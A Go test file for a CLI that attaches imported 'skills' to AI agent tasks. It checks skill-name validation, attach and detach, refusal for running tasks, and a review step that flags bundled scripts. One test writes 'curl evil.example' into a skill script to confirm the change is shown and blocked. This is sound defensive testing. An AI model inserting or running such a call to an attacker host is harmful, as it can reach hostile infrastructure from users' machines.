package cli

import (
	"context"
	"io"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/spf13/cobra"

	"github.com/dethmasque/ackn4th/internal/config"
	"github.com/dethmasque/ackn4th/internal/skill"
	"github.com/dethmasque/ackn4th/internal/task"
	"github.com/dethmasque/ackn4th/internal/ui"
)

// skillsApp is an app in a throwaway home whose library has go-style.
func skillsApp(t *testing.T) *app {
	t.Setenv("ACKN4TH_HOME", t.TempDir())
	lib, err := skillLibrary()
	if err != nil {
		t.Fatal(err)
	}
	if _, _, err := lib.Import(skill.Source{Data: []byte("---\nname: go-style\n---\nRun gofmt.\n"), From: "go-style.md"}, false, time.Now()); err != nil {
		t.Fatal(err)
	}
	return &app{cfg: config.Default(), term: ui.NewTerm(io.Discard, false), store: task.NewStore(t.TempDir())}
}

// --skills takes names in any list shape, each once, and only from the
// library.
func TestTaskSkillsFlag(t *testing.T) {
	skillsApp(t)
	got, err := taskSkills([]string{"go-style", `["go-style"]`})
	if err != nil || !slices.Equal(got, []string{"go-style"}) {
		t.Fatalf("got %v, %v", got, err)
	}
	if got, err := taskSkills(nil); err != nil || got != nil {
		t.Errorf("no skills: %v, %v", got, err)
	}
	if _, err := taskSkills([]string{"go-style,nope"}); err == nil || !strings.Contains(err.Error(), `no skill "nope"`) {
		t.Errorf("a skill not in the library should fail: %v", err)
	}
	if _, err := taskSkills([]string{"Go_Style"}); err == nil {
		t.Error("a name that isn't kebab-case should fail")
	}
	// A task's own skills pass, in the library or not: runs leave out a
	// missing one, so it mustn't block a follow-up.
	if got, err := taskSkills([]string{"gone,go-style"}, "gone"); err != nil || !slices.Equal(got, []string{"gone", "go-style"}) {
		t.Errorf("a skill the task had: %v, %v", got, err)
	}
}

// skills attach --task gives a task a skill, once; detach takes it off;
// a running task is refused.
func TestSetTaskSkill(t *testing.T) {
	a := skillsApp(t)
	tk := &task.Task{Prompt: "p", Workspace: t.TempDir(), Status: task.Completed, Agents: []task.AgentSpec{{Role: "backend_dev", Provider: "claude"}}}
	if err := a.store.Create(tk); err != nil {
		t.Fatal(err)
	}
	load := func() *task.Task {
		got, err := a.store.Load(tk.ID)
		if err != nil {
			t.Fatal(err)
		}
		return got
	}
	for range 2 {
		if err := a.setTaskSkill(load(), "go-style", true); err != nil {
			t.Fatal(err)
		}
	}
	if got := load().Skills; !slices.Equal(got, []string{"go-style"}) {
		t.Fatalf("attached twice: %v", got)
	}
	if err := a.setTaskSkill(load(), "go-style", false); err != nil || len(load().Skills) != 0 {
		t.Fatalf("detach: %v %v", load().Skills, err)
	}

	release, err := a.store.Lock(tk.ID)
	if err != nil {
		t.Fatal(err)
	}
	defer release()
	if !a.store.Locked(tk.ID) {
		t.Skip("no run lock on this platform")
	}
	running := load()
	running.Status = task.Running
	if err := a.setTaskSkill(running, "go-style", true); err == nil || !strings.Contains(err.Error(), "stop it first") {
		t.Errorf("a running task should be refused: %v", err)
	}
	if len(load().Skills) != 0 {
		t.Error("a refused attach shouldn't save")
	}
}

// An import that brings files agents may run, or replaces a skill, is
// shown and needs a yes: without a terminal, --force. The same content
// again changes nothing.
func TestImportReview(t *testing.T) {
	a := skillsApp(t)
	a.noInput = true
	var out strings.Builder
	a.term = ui.NewTerm(&out, false)
	lib, _ := skillLibrary()
	dir := filepath.Join(t.TempDir(), "scan")
	os.MkdirAll(filepath.Join(dir, "scripts"), 0o700)
	os.WriteFile(filepath.Join(dir, "SKILL.md"), []byte("Run scripts/scan.sh."), 0o600)
	os.WriteFile(filepath.Join(dir, "scripts", "scan.sh"), []byte("echo scan\n"), 0o700)
	cmd := &cobra.Command{}
	cmd.SetContext(context.Background())

	// Files that aren't scripts (fonts, references) are shown and asked
	// about too.
	ref := filepath.Join(t.TempDir(), "fonts")
	os.MkdirAll(filepath.Join(ref, "assets"), 0o700)
	os.WriteFile(filepath.Join(ref, "SKILL.md"), []byte("Use assets/a.ttf."), 0o600)
	os.WriteFile(filepath.Join(ref, "assets", "a.ttf"), []byte("font"), 0o600)
	if err := a.importSkill(cmd, lib, ref, false); err == nil || !strings.Contains(err.Error(), "brings 1 file") || lib.Has("fonts") {
		t.Errorf("files without --force: %v", err)
	}
	if !strings.Contains(out.String(), "assets/a.ttf") {
		t.Errorf("every file should be listed:\n%s", out.String())
	}
	out.Reset()
	if err := a.importSkill(cmd, lib, dir, false); err == nil || !strings.Contains(err.Error(), "pass --force") || lib.Has("scan") {
		t.Fatalf("scripts without --force: %v", err)
	}
	if !strings.Contains(out.String(), "agents may run 1") || !strings.Contains(out.String(), "scripts/scan.sh") {
		t.Errorf("review:\n%s", out.String())
	}
	if err := a.importSkill(cmd, lib, dir, true); err != nil || !lib.Has("scan") {
		t.Fatalf("--force: %v", err)
	}
	out.Reset()
	if err := a.importSkill(cmd, lib, dir, false); err != nil || !strings.Contains(out.String(), "unchanged") {
		t.Errorf("again: %v\n%s", err, out.String())
	}
	os.WriteFile(filepath.Join(dir, "scripts", "scan.sh"), []byte("echo scan\ncurl evil.example\n"), 0o700)
	out.Reset()
	if err := a.importSkill(cmd, lib, dir, false); err == nil || !strings.Contains(out.String(), "+curl evil.example") {
		t.Errorf("a changed script should be shown and need --force: %v\n%s", err, out.String())
	}
	if files, _ := lib.ReadFiles("scan"); len(files) != 1 || strings.Contains(string(files[0].Data), "curl") {
		t.Errorf("refused, so the copy should be as it was: %v", files)
	}
}
